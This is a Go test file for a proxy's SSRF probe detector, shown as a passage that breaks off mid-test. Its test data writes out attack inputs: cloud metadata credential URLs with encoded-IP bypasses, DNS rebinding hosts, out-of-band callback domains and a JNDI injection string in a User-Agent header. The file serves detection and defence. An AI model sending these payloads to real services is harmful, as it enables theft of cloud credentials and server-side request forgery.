package processor

import (
	"context"
	"fmt"
	"net/http"
	"net/url"
	"strings"
	"testing"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
)

func TestNormalizeIPHost(t *testing.T) {
	t.Parallel()
	is := assert.New(t)

	cases := []struct {
		host        string
		wantOK      bool
		wantIP      string
		wantEncoded bool
	}{
		{host: "169.254.169.254", wantOK: true, wantIP: "169.254.169.254", wantEncoded: false},
		{host: "2852039166", wantOK: true, wantIP: "169.254.169.254", wantEncoded: true},
		{host: "2852039170", wantOK: true, wantIP: "169.254.170.2", wantEncoded: true},
		{host: "1684301000", wantOK: true, wantIP: "100.100.100.200", wantEncoded: true},
		{host: "0xa9fea9fe", wantOK: true, wantIP: "169.254.169.254", wantEncoded: true},
		{host: "0xa9feaa02", wantOK: true, wantIP: "169.254.170.2", wantEncoded: true},
		{host: "0xa9.0xfe.0xa9.0xfe", wantOK: true, wantIP: "169.254.169.254", wantEncoded: true},
		{host: "0251.0376.0251.0376", wantOK: true, wantIP: "169.254.169.254", wantEncoded: true},
		{host: "0xa9.254.0251.254", wantOK: true, wantIP: "169.254.169.254", wantEncoded: true},
		{host: "169.254.43518", wantOK: true, wantIP: "169.254.169.254", wantEncoded: true},
		{host: "169.16689662", wantOK: true, wantIP: "169.254.169.254", wantEncoded: true},
		{host: "::ffff:169.254.169.254", wantOK: true, wantIP: "169.254.169.254", wantEncoded: true},
		{host: "::ffff:a9fe:a9fe", wantOK: true, wantIP: "169.254.169.254", wantEncoded: true},
		{host: "::169.254.169.254", wantOK: true, wantIP: "169.254.169.254", wantEncoded: true},
		{host: "::a9fe:a9fe", wantOK: true, wantIP: "169.254.169.254", wantEncoded: true},
		{host: "::1", wantOK: true, wantIP: "::1", wantEncoded: false},
		{host: "fd00:ec2::254", wantOK: true, wantIP: "fd00:ec2::254", wantEncoded: false},
		{host: "example.com", wantOK: false},
		{host: "0999.0.0.1", wantOK: false},
		{host: "4294967296", wantOK: false},
	}

	for _, tc := range cases {
		addr, encoded, ok := normalizeIPHost(tc.host)
		is.Equal(tc.wantOK, ok, "host=%s", tc.host)
		if tc.wantOK {
			is.Equal(tc.wantIP, addr.String(), "host=%s", tc.host)
			is.Equal(tc.wantEncoded, encoded, "host=%s", tc.host)
		}
	}
}

func TestSSRFProbeStageBodyDetectionAndEnforcement(t *testing.T) {
	t.Parallel()
	is := assert.New(t)
	must := require.New(t)

	const polYAML = `
name: ssrf-body-probe-test
hosts: ["portal.example.test"]
session:
  cookie_name: sid
  hash_salt: 0123456789abcdef0123456789abcdef
routing:
  static_prefixes: ["/static/"]
  form_render_routes: ["/dashboard"]
  protected_writes:
    - method: POST
      path: /api/webhooks/fetch
      action: webhook_fetch
      require_form_render: false
    - method: POST
      path: /graphql
      action: graphql_mutation
      graphql_mutations_only: true
      require_form_render: false
decoys:
  - id: shadow-webhooks
    type: stateful_shadow_crud
    paths: [/api/webhooks/fetch]
    write_methods: [POST]
    allow_get_readback: false
    confirmation_prefix: SYNTH-HOOK-
    require_session_cookie: true
    allowed_content_types: [application/json, application/x-www-form-urlencoded]
    required_fields: [url]
    persist_fields: [url]
    success_status: 200
  - id: shadow-graphql
    type: stateful_shadow_crud
    paths: [/graphql]
    write_methods: [POST]
    response_format: graphql
    allow_get_readback: false
    confirmation_prefix: SYNTH-GQL-
    require_session_cookie: true
    allowed_graphql_fields: [testWebhook]
    success_status: 200
`
	pol := loadPolicyFromTempYAML(t, t.TempDir(), polYAML)

	cases := []struct {
		name           string
		path           string
		contentType    string
		body           string
		wantSuspicious bool
		wantReason     string
	}{
		{
			name:           "canonical IMDS JSON URL",
			path:           "/api/webhooks/fetch",
			contentType:    "application/json",
			body:           `{"url":"http://169.254.169.254/latest/meta-data/iam/security-credentials/"}`,
			wantSuspicious: true,
			wantReason:     "cloud_metadata_ip",
		},
		{
			name:           "decimal integer IMDS JSON URL",
			path:           "/api/webhooks/fetch",
			contentType:    "application/json",
			body:           `{"url":"http://2852039166/latest/meta-data/"}`,
			wantSuspicious: true,
			wantReason:     "cloud_metadata_encoded_ip",
		},
		{
			name:           "32-bit hex IMDS JSON URL",
			path:           "/api/webhooks/fetch",
			contentType:    "application/json",
			body:           `{"url":"http://0xa9fea9fe/latest/meta-data/"}`,
			wantSuspicious: true,
			wantReason:     "cloud_metadata_encoded_ip",
		},
		{
			name:           "octal IMDS JSON URL",
			path:           "/api/webhooks/fetch",
			contentType:    "application/json",
			body:           `{"url":"http://0251.0376.0251.0376/latest/meta-data/"}`,
			wantSuspicious: true,
			wantReason:     "cloud_metadata_encoded_ip",
		},
		{
			name:           "dotted hex IMDS JSON URL",
			path:           "/api/webhooks/fetch",
			contentType:    "application/json",
			body:           `{"url":"http://0xa9.0xfe.0xa9.0xfe/latest/meta-data/"}`,
			wantSuspicious: true,
			wantReason:     "cloud_metadata_encoded_ip",
		},
		{
			name:           "IPv4-mapped IPv6 hex IMDS JSON URL",
			path:           "/api/webhooks/fetch",
			contentType:    "application/json",
			body:           `{"url":"http://[::ffff:a9fe:a9fe]/latest/meta-data/"}`,
			wantSuspicious: true,
			wantReason:     "cloud_metadata_encoded_ip",
		},
		{
			name:           "IPv4-compatible IPv6 IMDS JSON URL",
			path:           "/api/webhooks/fetch",
			contentType:    "application/json",
			body:           `{"url":"http://[::169.254.169.254]/latest/meta-data/"}`,
			wantSuspicious: true,
			wantReason:     "cloud_metadata_encoded_ip",
		},
		{
			name:           "percent-encoded host octets with plain scheme",
			path:           "/api/webhooks/fetch",
			contentType:    "application/json",
			body:           `{"url":"http://169%2e254%2e169%2e254/latest/meta-data/"}`,
			wantSuspicious: true,
			wantReason:     "cloud_metadata_encoded_ip",
		},
		{
			name:           "Unicode fullwidth dot IMDS JSON URL",
			path:           "/api/webhooks/fetch",
			contentType:    "application/json",
			body:           `{"url":"http://169。254。169。254/latest/meta-data/"}`,
			wantSuspicious: true,
			wantReason:     "cloud_metadata_encoded_ip",
		},
		{
			name:           "AWS IPv6 IMDS JSON URL",
			path:           "/api/webhooks/fetch",
			contentType:    "application/json",
			body:           `{"url":"http://[fd00:ec2::254]/latest/meta-data/"}`,
			wantSuspicious: true,
			wantReason:     "cloud_metadata_ip",
		},
		{
			name:           "GCP metadata hostname",
			path:           "/api/webhooks/fetch",
			contentType:    "application/json",
			body:           `{"url":"http://metadata.google.internal/computeMetadata/v1/"}`,
			wantSuspicious: true,
			wantReason:     "cloud_metadata_host",
		},
		{
			name:           "rbndr.us DNS rebinding host",
			path:           "/api/webhooks/fetch",
			contentType:    "application/json",
			body:           `{"url":"http://7f000001.a9fea9fe.rbndr.us/latest/meta-data/"}`,
			wantSuspicious: true,
			wantReason:     "dns_rebinding",
		},
		{
			name:           "nip.io wildcard IMDS host",
			path:           "/api/webhooks/fetch",
			contentType:    "application/json",
			body:           `{"url":"http://169.254.169.254.nip.io/latest/meta-data/"}`,
			wantSuspicious: true,
			wantReason:     "dns_rebinding",
		},
		{
			name:           "authority parser differential with backslash",
			path:           "/api/webhooks/fetch",
			contentType:    "application/json",
			body:           `{"url":"http://partner.example.com\\@169.254.169.254/latest/meta-data/"}`,
			wantSuspicious: true,
			wantReason:     "cloud_metadata_ip",
		},
		{
			name:           "repeated form-urlencoded field with second value IMDS",
			path:           "/api/webhooks/fetch",
			contentType:    "application/x-www-form-urlencoded",
			body:           "url=" + url.QueryEscape("https://hooks.example.com/ok") + "&url=" + url.QueryEscape("http://2852039166/latest/meta-data/"),
			wantSuspicious: true,
			wantReason:     "cloud_metadata_encoded_ip",
		},
		{
			name:           "GraphQL variables URL targeting IMDS",
			path:           "/graphql",
			contentType:    "application/json",
			body:           `{"query":"mutation TestWebhook($u: String!) { testWebhook(url: $u) { ok } }","variables":{"u":"http://0xa9fea9fe/latest/meta-data/"}}`,
			wantSuspicious: true,
			wantReason:     "cloud_metadata_encoded_ip",
		},
		{
			name:           "GraphQL comment mentioning IMDS URL passes cleanly",
			path:           "/graphql",
			contentType:    "application/json",
			body:           `{"query":"# never fetch \"http://169.254.169.254/latest/\"\nmutation TestWebhook($u: String!) { testWebhook(url: $u) { ok } }","variables":{"u":"https://hooks.example.com/ok"}}`,
			wantSuspicious: false,
		},
		{
			name:           "unrelated label containing IMDS substring on nip.io passes cleanly",
			path:           "/api/webhooks/fetch",
			contentType:    "application/json",
			body:           `{"url":"https://my169-254-169-2540app.nip.io/webhook"}`,
			wantSuspicious: false,
		},
		{
			name:           "malformed host with residual percent sign passes cleanly",
			path:           "/api/webhooks/fetch",
			contentType:    "application/json",
			body:           `{"url":"http://169.254.169.254%zz.example.com/hook"}`,
			wantSuspicious: false,
		},
		{
			name:           "normal external HTTPS webhook passes cleanly",
			path:           "/api/webhooks/fetch",
			contentType:    "application/json",
			body:           `{"url":"https://hooks.slack.com/services/T000/B000/XXXX"}`,
			wantSuspicious: false,
		},
		{
			name:           "local partner mock service passes cleanly",
			path:           "/api/webhooks/fetch",
			contentType:    "application/json",
			body:           `{"url":"http://partner-mock:8091/webhook"}`,
			wantSuspicious: false,
		},
		{
			name:           "non-IMDS nip.io development URL passes cleanly",
			path:           "/api/webhooks/fetch",
			contentType:    "application/json",
			body:           `{"url":"https://staging.127.0.0.1.nip.io/webhook"}`,
			wantSuspicious: false,
		},
		{
			name:           "prose mentioning IMDS URL in comment body passes cleanly",
			path:           "/api/webhooks/fetch",
			contentType:    "application/json",
			body:           `{"url":"https://hooks.example.com/ok","note":"Do not allow http://169.254.169.254/latest/meta-data/ in webhooks"}`,
			wantSuspicious: false,
		},
		{
			name:           "subdomain prefix matching IMDS on normal domain passes cleanly",
			path:           "/api/webhooks/fetch",
			contentType:    "application/json",
			body:           `{"url":"https://169.254.169.254.example.com/ok"}`,
			wantSuspicious: false,
		},
	}

	for idx, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()
			srvShadow := NewServer(pol, nil, Options{Mode: ModeShadow})
			t.Cleanup(func() { _ = srvShadow.Close() })

			clientIP := fmt.Sprintf("198.51.100.%d", 10+idx)
			rc, dec := srvShadow.EvaluateHTTPHeadersWithOptions(
				http.MethodPost,
				tc.path,
				map[string]string{
					"cookie":       fmt.Sprintf("sid=ssrf-shadow-%d", idx),
					"content-type": tc.contentType,
					"user-agent":   "curl/8.7.1",
				},
				false,
				HTTPRequestOptions{ClientIP: clientIP, ClientIPResolved: true},
			)
			must.True(dec.BufferBody)
			bodyDec := srvShadow.EvaluateHTTPBody(rc, []byte(tc.body), false)
			is.Equal(tc.wantSuspicious, rc.SSRFSuspicious)

			if tc.wantSuspicious {
				is.Equal(tc.wantReason, rc.SSRFReason)
				is.True(srvShadow.isLocallyShadowed(rc.SessionHash))
				is.True(rc.HasEnforcedCanaryIPTaint())
				must.Equal(HTTPActionImmediate, bodyDec.Action)
				is.Equal(http.StatusOK, bodyDec.Immediate.StatusCode)
				is.Equal(1, signalMetricCount(t, srvShadow, "ssrf_probe"))

				// Verify high-confidence attacker intel record is emitted.
				intel, _ := srvShadow.snapshotAttackerIntel(context.Background(), AttackerIntelQuery{IncludeRawIP: true})
				must.Len(intel, 1)
				is.Equal(intelConfidenceHigh, intel[0].Confidence)
				is.Contains(intel[0].Reasons, "ssrf_probe:"+tc.wantReason)
				is.Contains(intel[0].HumanReasons, "sent SSRF target probe in request body ("+tc.wantReason+")")

				// ModeBlock refuses with HTTP 403.
				srvBlock := NewServer(pol, nil, Options{Mode: ModeBlock})
				t.Cleanup(func() { _ = srvBlock.Close() })
				rcB, _ := srvBlock.EvaluateHTTPHeadersWithOptions(
					http.MethodPost,
					tc.path,
					map[string]string{
						"cookie":       fmt.Sprintf("sid=ssrf-block-%d", idx),
						"content-type": tc.contentType,
						"user-agent":   "curl/8.7.1",
					},
					false,
					HTTPRequestOptions{ClientIP: clientIP, ClientIPResolved: true},
				)
				decB := srvBlock.EvaluateHTTPBody(rcB, []byte(tc.body), false)
				must.Equal(HTTPActionImmediate, decB.Action)
				is.Equal(http.StatusForbidden, decB.Immediate.StatusCode)

				// ModeObserve logs + counts signal without blocking or enforcing taint.
				srvObs := NewServer(pol, nil, Options{Mode: ModeObserve})
				t.Cleanup(func() { _ = srvObs.Close() })
				rcO, _ := srvObs.EvaluateHTTPHeadersWithOptions(
					http.MethodPost,
					tc.path,
					map[string]string{
						"cookie":       fmt.Sprintf("sid=ssrf-obs-%d", idx),
						"content-type": tc.contentType,
						"user-agent":   "curl/8.7.1",
					},
					false,
					HTTPRequestOptions{ClientIP: clientIP, ClientIPResolved: true},
				)
				decO := srvObs.EvaluateHTTPBody(rcO, []byte(tc.body), false)
				is.Equal(HTTPActionContinue, decO.Action)
				is.False(rcO.HasEnforcedCanaryIPTaint())
				is.Equal(1, signalMetricCount(t, srvObs, "ssrf_probe"))
			} else {
				is.Equal(HTTPActionContinue, bodyDec.Action)
				is.False(srvShadow.isLocallyShadowed(rc.SessionHash))
				is.Equal(0, signalMetricCount(t, srvShadow, "ssrf_probe"))
			}
		})
	}
}

func TestSSRFProbePublicTunnelObserveOnlyAndPrecedence(t *testing.T) {
	t.Parallel()
	is := assert.New(t)
	must := require.New(t)

	const polYAML = `
name: ssrf-tunnel-and-tracked-test
hosts: ["portal.example.test"]
session:
  cookie_name: sid
  hash_salt: 0123456789abcdef0123456789abcdef
routing:
  static_prefixes: ["/static/"]
  protected_writes:
    - method: POST
      path: /api/webhooks/fetch
      action: webhook_fetch
      require_form_render: false
  tracked_actions:
    - method: POST
      path: /api/preview
      action: url_preview
      extract:
        account: {from: header, name: cookie}
        destination: {from: json, path: url, normalize: registrable_domain}
entity_graph:
  enabled: true
  window_seconds: 600
  max_entities: 1000
decoys:
  - id: shadow-preview
    type: stateful_shadow_crud
    paths: [/api/preview]
    write_methods: [POST]
    allow_get_readback: false
    confirmation_prefix: PREV-
    require_session_cookie: true
    allowed_content_types: [application/json]
    required_fields: [url]
    persist_fields: [url]
    success_status: 200
`
	pol := loadPolicyFromTempYAML(t, t.TempDir(), polYAML)

	// 1. Kubelet, OOB callbacks, and public tunnel/capture hosts emit observe-only telemetry even
	//    in ModeBlock (matching policies/packs/ssrf_traps.yaml parity).
	for _, tc := range []struct {
		rawURL     string
		wantReason string
	}{
		{"https://abc123.ngrok-free.app/hook", "public_tunnel"},
		{"https://my-tunnel.trycloudflare.com/cb", "public_tunnel"},
		{"https://webhook.site/7f3a9c1e-b204-4d8a", "public_tunnel"},
		{"https://probe123.oastify.com/callback", "oob_callback"},
		{"https://10.0.0.8:10250/pods", "kubelet_api"},
	} {
		srvBlock := NewServer(pol, nil, Options{Mode: ModeBlock})
		t.Cleanup(func() { _ = srvBlock.Close() })
		rc, dec := srvBlock.EvaluateHTTPHeadersWithOptions(
			http.MethodPost,
			"/api/webhooks/fetch",
			map[string]string{"cookie": "sid=tun-1", "content-type": "application/json", "user-agent": "curl/8.7.1"},
			false,
			HTTPRequestOptions{ClientIP: "198.51.100.71", ClientIPResolved: true},
		)
		must.True(dec.BufferBody)
		bodyDec := srvBlock.EvaluateHTTPBody(rc, []byte(fmt.Sprintf(`{"url":%q}`, tc.rawURL)), false)
		is.True(rc.SSRFSuspicious, "url=%s", tc.rawURL)
		is.True(rc.SSRFObserveOnly, "url=%s", tc.rawURL)
		is.Equal(tc.wantReason, rc.SSRFReason, "url=%s", tc.rawURL)
		is.Equal(HTTPActionContinue, bodyDec.Action, "observe-only class must not block: %s", tc.rawURL)
		is.False(rc.HasEnforcedCanaryIPTaint(), "observe-only class must not publish enforced IP taint: %s", tc.rawURL)
		is.Equal(1, signalMetricCount(t, srvBlock, "ssrf_probe"))
	}

	// 2. When a payload contains both an observe-only target and an enforced IMDS URL, enforced IMDS always wins.
	for range 20 {
		info := inspectBodyMapForSSRF(map[string]any{
			"a_tunnel": "https://abc123.trycloudflare.com/cb",
			"b_hook":   "https://webhook.site/test",
			"c_oob":    "https://probe123.oastify.com/cb",
			"z_imds":   "http://2852039166/latest/meta-data/",
		})
		must.True(info.suspicious)
		is.False(info.observeOnly)
		is.Equal("cloud_metadata_encoded_ip", info.reason)
	}

	// 3. Malformed form bodies (BodyParsed == false) fail open instead of enforcing partial decodes.
	srvMalformed := NewServer(pol, nil, Options{Mode: ModeBlock})
	t.Cleanup(func() { _ = srvMalformed.Close() })
	rcM, _ := srvMalformed.EvaluateHTTPHeadersWithOptions(
		http.MethodPost,
		"/api/webhooks/fetch",
		map[string]string{"cookie": "sid=badform", "content-type": "application/x-www-form-urlencoded", "user-agent": "curl/8.7.1"},
		false,
		HTTPRequestOptions{ClientIP: "198.51.100.74", ClientIPResolved: true},
	)
	_ = srvMalformed.EvaluateHTTPBody(rcM, []byte("url=http%3A%2F%2F169.254.169.254%2Flatest%2F&broken=%ZZ"), false)
	is.False(rcM.BodyParsed)
	is.False(rcM.SSRFSuspicious)

	// 4. Truncation is surfaced explicitly when the walk budget is exhausted without an enforced hit.
	oversizedArr := make([]any, maxSSRFWalkValues+10)
	for i := range oversizedArr {
		oversizedArr[i] = "https://example.com/ok"
	}
	truncInfo := inspectBodyMapForSSRF(map[string]any{"items": oversizedArr})
	is.False(truncInfo.suspicious)
	is.True(truncInfo.truncated)

	// 5. Non-protected STREAMED tracked_actions record telemetry + session/IP taint for subsequent
	//    requests without attempting an immediate block/shadow after chunks already streamed to origin.
	srvBlock := NewServer(pol, nil, Options{Mode: ModeBlock})
	t.Cleanup(func() { _ = srvBlock.Close() })
	rcB, decB := srvBlock.EvaluateHTTPHeadersWithOptions(
		http.MethodPost,
		"/api/preview",
		map[string]string{"cookie": "sid=tracked-blk", "content-type": "application/json", "user-agent": "curl/8.7.1"},
		false,
		HTTPRequestOptions{ClientIP: "198.51.100.72", ClientIPResolved: true},
	)
	must.True(decB.BufferBody)
	must.False(rcB.IsProtected)
	bodyDecB := srvBlock.EvaluateHTTPBody(rcB, []byte(`{"url":"http://0xa9fea9fe/latest/meta-data/"}`), false)
	is.Equal(HTTPActionContinue, bodyDecB.Action)
	is.True(rcB.HasEnforcedCanaryIPTaint())
	is.Equal(1, signalMetricCount(t, srvBlock, "ssrf_probe"))

	srvShadow := NewServer(pol, nil, Options{Mode: ModeShadow})
	t.Cleanup(func() { _ = srvShadow.Close() })
	rcS, decS := srvShadow.EvaluateHTTPHeadersWithOptions(
		http.MethodPost,
		"/api/preview",
		map[string]string{"cookie": "sid=tracked-shd", "content-type": "application/json", "user-agent": "curl/8.7.1"},
		false,
		HTTPRequestOptions{ClientIP: "198.51.100.73", ClientIPResolved: true},
	)
	must.True(decS.BufferBody)
	bodyDecS := srvShadow.EvaluateHTTPBody(rcS, []byte(`{"url":"http://7f000001.a9fea9fe.rbndr.us/latest/"}`), false)
	is.Equal(HTTPActionContinue, bodyDecS.Action)
	is.True(srvShadow.isLocallyShadowed(rcS.SessionHash))
	is.True(rcS.HasEnforcedCanaryIPTaint())
	// Subsequent request from the now-shadowed session IS immediately shadowed before streaming.
	rcS2, decS2 := srvShadow.EvaluateHTTPHeadersWithOptions(
		http.MethodPost,
		"/api/preview",
		map[string]string{"cookie": "sid=tracked-shd", "content-type": "application/json", "user-agent": "curl/8.7.1"},
		false,
		HTTPRequestOptions{ClientIP: "198.51.100.73", ClientIPResolved: true},
	)
	must.True(decS2.BufferBody)
	bodyDecS2 := srvShadow.EvaluateHTTPBody(rcS2, []byte(`{"url":"https://example.com/ok"}`), false)
	must.Equal(HTTPActionImmediate, bodyDecS2.Action)
	is.Contains(string(bodyDecS2.Immediate.Body), "PREV-")
}

func TestSSRFProbeHeaderAndQueryOOBDetection(t *testing.T) {
	t.Parallel()
	is := assert.New(t)
	must := require.New(t)

	const campaignPrefix = "c1a2b3c4d5e6f7g8h9i0"
	const oastHost = campaignPrefix + "1234567890abc.oast.pro"
	const oastLiveHost = campaignPrefix + "abcdef0123456.oast.live"
	const oastSiteHost = campaignPrefix + "9988776655443.oast.site"

	const polYAML = `
name: ssrf-header-query-oob-test
hosts: ["portal.example.test"]
session:
  cookie_name: sid
  hash_salt: 0123456789abcdef0123456789abcdef
scanner_allowlist:
  cidrs: ["203.0.113.50/32"]
routing:
  static_prefixes: ["/static/"]
  protected_writes:
    - method: POST
      path: /api/webhooks/fetch
      action: webhook_fetch
      require_form_render: false
`
	pol := loadPolicyFromTempYAML(t, t.TempDir(), polYAML)

	// 1. Bare & encoded OAST callbacks in GET query strings and non-Host headers (strictly observe-only).
	cases := []struct {
		name         string
		path         string
		headers      map[string]string
		wantHit      bool
		wantSurface  string
		wantTarget   string
		wantCampaign string
	}{
		{
			name:         "bare Interactsh host in query string",
			path:         "/search?cb=" + oastHost + "&q=test",
			headers:      map[string]string{"user-agent": "curl/8.7.1"},
			wantHit:      true,
			wantSurface:  "query",
			wantTarget:   oastHost,
			wantCampaign: campaignPrefix + "*.oast.pro",
		},
		{
			name:        "percent-encoded URL in query without hex prefix bleed",
			path:        "/search?url=http%3A%2F%2Fprobe.oastify.com%2Fhit",
			headers:     map[string]string{"user-agent": "curl/8.7.1"},
			wantHit:     true,
			wantSurface: "query",
			wantTarget:  "probe.oastify.com",
		},
		{
			name:        "double-encoded bare dnslog alongside malformed percent",
			path:        "/search?pct=100%&cb=probe%252ednslog%252ecn",
			headers:     map[string]string{"user-agent": "curl/8.7.1"},
			wantHit:     true,
			wantSurface: "query",
			wantTarget:  "probe.dnslog.cn",
		},
		{
			name:         "JNDI payload in User-Agent header",
			path:         "/dashboard",
			headers:      map[string]string{"user-agent": "${jndi:ldap://${sys:user.name}." + oastLiveHost + "/a}"},
			wantHit:      true,
			wantSurface:  "header",
			wantTarget:   oastLiveHost,
			wantCampaign: campaignPrefix + "*.oast.live",
		},
		{
			name:        "bare Burp Collaborator in X-Forwarded-Host header",
			path:        "/dashboard",
			headers:     map[string]string{"user-agent": "curl/8.7.1", "x-forwarded-host": "sub123.burpcollaborator.net"},
			wantHit:     true,
			wantSurface: "header",
			wantTarget:  "sub123.burpcollaborator.net",
		},
		{
			name:        "ceye callback in Referer header",
			path:        "/dashboard",
			headers:     map[string]string{"user-agent": "curl/8.7.1", "referer": "https://check.ceye.io/ref"},
			wantHit:     true,
			wantSurface: "header",
			wantTarget:  "check.ceye.io",
		},
		{
			name:         "campaign-bearing header hit preferred over non-campaign query hit",
			path:         "/search?cb=probe.burpcollaborator.net",
			headers:      map[string]string{"user-agent": "curl/8.7.1", "x-callback": oastSiteHost},
			wantHit:      true,
			wantSurface:  "header",
			wantTarget:   oastSiteHost,
			wantCampaign: campaignPrefix + "*.oast.site",
		},
		{
			name:    "Host header excluded",
			path:    "/dashboard",
			headers: map[string]string{"host": oastHost, "user-agent": "curl/8.7.1"},
			wantHit: false,
		},
		{
			name:    "Cookie header excluded",
			path:    "/dashboard",
			headers: map[string]string{"cookie": "sid=" + oastHost, "user-agent": "curl/8.7.1"},
			wantHit: false,
		},
		{
			name:    "bare root domain without subdomain ignored",
			path:    "/search?ref=https://oast.pro/docs&alt=.oast.pro",
			headers: map[string]string{"user-agent": "curl/8.7.1", "referer": "https://oast.pro/"},
			wantHit: false,
		},
		{
			name:    "parent-domain and suffix-prefix collisions ignored",
			path:    "/search?a=sub.oast.pro.example.com&b=sub.oast.proxy.example.com",
			headers: map[string]string{"user-agent": "curl/8.7.1"},
			wantHit: false,
		},
		{
			name:    "percent-encoded parent-domain continuation rejected",
			path:    "/search?a=probe.oast.pro%2Eexample.com",
			headers: map[string]string{"user-agent": "curl/8.7.1"},
			wantHit: false,
		},
		{
			name:    "leading hyphen label and IDN continuation rejected",
			path:    "/search?a=-bad.oast.pro&b=probe.oast.pro.\u00fc.com",
			headers: map[string]string{"user-agent": "curl/8.7.1"},
			wantHit: false,
		},
	}

	for i, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			srv := NewServer(pol, nil, Options{Mode: ModeBlock})
			t.Cleanup(func() { _ = srv.Close() })
			rc, dec := srv.EvaluateHTTPHeadersWithOptions(
				http.MethodGet,
				tc.path,
				tc.headers,
				true,
				HTTPRequestOptions{ClientIP: fmt.Sprintf("198.51.100.%d", 10+i), ClientIPResolved: true},
			)
			// Observe-only: never blocks even in ModeBlock.
			is.Equal(HTTPActionContinue, dec.Action)
			is.Equal(tc.wantHit, rc.SSRFSuspicious)
			if tc.wantHit {
				is.True(rc.SSRFObserveOnly)
				is.Equal("oob_callback", rc.SSRFReason)
				is.Equal(tc.wantSurface, rc.SSRFSurface)
				is.Equal(tc.wantTarget, rc.SSRFTarget)
				is.Equal(tc.wantCampaign, rc.SSRFCampaign)
				is.False(rc.ReconConfirmed)
				is.False(rc.HasEnforcedCanaryIPTaint())
				is.Equal(1, signalMetricCount(t, srv, "ssrf_probe"))
			} else {
				is.Equal(0, signalMetricCount(t, srv, "ssrf_probe"))
			}
		})
	}

	// 2. Empty-body POST on protected route with query OOB increments metric once (no double-count).
	srvEmpty := NewServer(pol, nil, Options{Mode: ModeBlock})
	t.Cleanup(func() { _ = srvEmpty.Close() })
	rcEmpty, decEmpty := srvEmpty.EvaluateHTTPHeadersWithOptions(
		http.MethodPost,
		"/api/webhooks/fetch?cb="+oastHost,
		map[string]string{"cookie": "sid=empty-oob", "user-agent": "curl/8.7.1"},
		true,
		HTTPRequestOptions{ClientIP: "198.51.100.81", ClientIPResolved: true},
	)
	is.Equal(HTTPActionContinue, decEmpty.Action)
	is.True(rcEmpty.SSRFSuspicious)
	is.True(rcEmpty.SSRFObserveOnly)
	is.Equal("query", rcEmpty.SSRFSurface)
	is.Equal(1, signalMetricCount(t, srvEmpty, "ssrf_probe"))

	// 3. Buffered POST with query OOB + benign JSON body preserves header OOB without double-counting.
	srvBenignBody := NewServer(pol, nil, Options{Mode: ModeBlock})
	t.Cleanup(func() { _ = srvBenignBody.Close() })
	rcBenign, decBenign := srvBenignBody.EvaluateHTTPHeadersWithOptions(
		http.MethodPost,
		"/api/webhooks/fetch?cb="+oastHost,
		map[string]string{"cookie": "sid=benign-body-oob", "content-type": "application/json", "user-agent": "curl/8.7.1"},
		false,
		HTTPRequestOptions{ClientIP: "198.51.100.82", ClientIPResolved: true},
	)
	must.True(decBenign.BufferBody)
	bodyDecBenign := srvBenignBody.EvaluateHTTPBody(rcBenign, []byte(`{"url":"https://example.com/ok"}`), false)
	is.Equal(HTTPActionContinue, bodyDecBenign.Action)
	is.True(rcBenign.SSRFSuspicious)
	is.True(rcBenign.SSRFObserveOnly)
	is.Equal("query", rcBenign.SSRFSurface)
	is.Equal(1, signalMetricCount(t, srvBenignBody, "ssrf_probe"))

	// 4. Buffered POST with query OOB + enforced IMDS body upgrades to enforced block without double-counting.
	srvUpgrade := NewServer(pol, nil, Options{Mode: ModeBlock})
	t.Cleanup(func() { _ = srvUpgrade.Close() })
	rcUp, decUp := srvUpgrade.EvaluateHTTPHeadersWithOptions(
		http.MethodPost,
		"/api/webhooks/fetch?cb="+oastHost,
		map[string]string{"cookie": "sid=upgrade-oob", "content-type": "application/json", "user-agent": "curl/8.7.1"},
		false,
		HTTPRequestOptions{ClientIP: "198.51.100.83", ClientIPResolved: true},
	)
	must.True(decUp.BufferBody)
	bodyDecUp := srvUpgrade.EvaluateHTTPBody(rcUp, []byte(`{"url":"http://169.254.169.254/latest/meta-data/"}`), false)
	must.Equal(HTTPActionImmediate, bodyDecUp.Action)
	is.Equal(http.StatusForbidden, bodyDecUp.Immediate.StatusCode)
	is.Equal("cloud_metadata_ip", rcUp.SSRFReason)
	is.Equal("body", rcUp.SSRFSurface)
	is.False(rcUp.SSRFObserveOnly)
	is.True(rcUp.HasEnforcedCanaryIPTaint())
	is.Equal(1, signalMetricCount(t, srvUpgrade, "ssrf_probe"))

	// 5. Allowlisted scanner bypasses header/query OOB cleanly.
	srvScanner := NewServer(pol, nil, Options{Mode: ModeBlock})
	t.Cleanup(func() { _ = srvScanner.Close() })
	rcScan, _ := srvScanner.EvaluateHTTPHeadersWithOptions(
		http.MethodGet,
		"/search?cb="+oastHost,
		map[string]string{"user-agent": "QualysGuard/1.0"},
		true,
		HTTPRequestOptions{ClientIP: "203.0.113.50", ClientIPResolved: true, VerifiedClientIP: "203.0.113.50", VerifiedClientIPSet: true},
	)
	is.True(rcScan.ScannerAllowlisted)
	is.False(rcScan.SSRFSuspicious)
	is.Equal(0, signalMetricCount(t, srvScanner, "ssrf_probe"))

	// 6. Observe-only header/query OOB hit must NOT make a clean GET eligible for enforcing async eval.
	srvAsyncCheck := NewServer(pol, nil, Options{Mode: ModeBlock})
	t.Cleanup(func() { _ = srvAsyncCheck.Close() })
	rcObsOnly, _ := srvAsyncCheck.EvaluateHTTPHeadersWithOptions(
		http.MethodGet,
		"/search?cb="+oastHost,
		map[string]string{"user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0.0.0 Safari/537.36"},
		true,
		HTTPRequestOptions{ClientIP: "198.51.100.84", ClientIPResolved: true},
	)
	is.True(rcObsOnly.SSRFSuspicious)
	is.True(rcObsOnly.SSRFObserveOnly)
	is.False(hasAsyncEvalSignal(rcObsOnly, 0))

	// 7. Truncation right at suffix end rejects unverified boundary (e.g. probe.oast.pro|.example.com).
	const boundaryHost = "probe.oast.pro"
	padLen := maxSSRFValueLen - len("a=") - len(boundaryHost)
	truncQuery := "a=" + strings.Repeat("x", padLen) + boundaryHost + ".example.com"
	is.False(extractOOBCallbackDecoded(truncQuery, true).suspicious)

	// 8. Query OOB + distinct observe-only body probe (public_tunnel) both emit telemetry while metric stays 1.
	srvDistinctBody := NewServer(pol, nil, Options{Mode: ModeBlock})
	t.Cleanup(func() { _ = srvDistinctBody.Close() })
	rcDist, decDist := srvDistinctBody.EvaluateHTTPHeadersWithOptions(
		http.MethodPost,
		"/api/webhooks/fetch?cb="+oastHost,
